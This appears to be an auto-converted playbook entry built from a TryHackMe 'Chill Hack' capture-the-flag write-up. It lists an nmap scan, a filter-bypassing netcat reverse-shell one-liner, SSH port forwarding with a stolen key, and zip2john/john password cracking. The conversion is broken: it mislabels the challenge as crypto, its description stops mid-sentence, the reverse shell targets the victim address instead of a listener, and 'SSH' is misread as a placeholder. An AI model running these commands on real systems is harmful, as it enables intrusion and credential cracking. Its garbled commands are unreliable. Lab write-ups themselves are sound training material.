---
id: challenge-chill-hack-8e5da5
name: Chill Hack
description: write-up or Tryhackme room chill hack Difficulty Level - Easy Start with Nmap Scan we can see FTP anonymous login available, log into FTP and get the files available then as usual run gobuster on websile We can find directory name "/secret" when we go to that end point it let us run command in it, but some commands are filtered, we need to bypass filter. you can find the methods to bypass filter in here. after you find the method you can easily get reverse shell, i used this bypass and comand to get shell. after we got shell we need to move to more stable shell, type below command accocding to
category: crypto
triggers: [chill hack, general, unknown, chill, hack]
tools: [nmap, gobuster, netcat, python, file, steghide, john, docker]
artifacts: [.zip, .txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: munazzir-tryhackme-writeup-b3c96ab257a4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Chill Hack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-b3c96ab257a4.json` (`TECH-8D1A9C8F85171FED`)
**Source validation:** `imported`

## When to use

- Chill Hack
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -A -oN initial {target_ip}
```

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: "r"m /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 1234 >/tmp/f

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
SSH -L 9001:127.0.0.1:9001 -i id_rsa appar@{target_ip}
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: $ zip2john backup.zip > hash $ john --wordlist=/opt/rockyou.txt hash

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
echo "ENCODED PASSWORD" | base64 -d
```

## Placeholders to review

`SSH`, `ENCODED`, `PASSWORD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
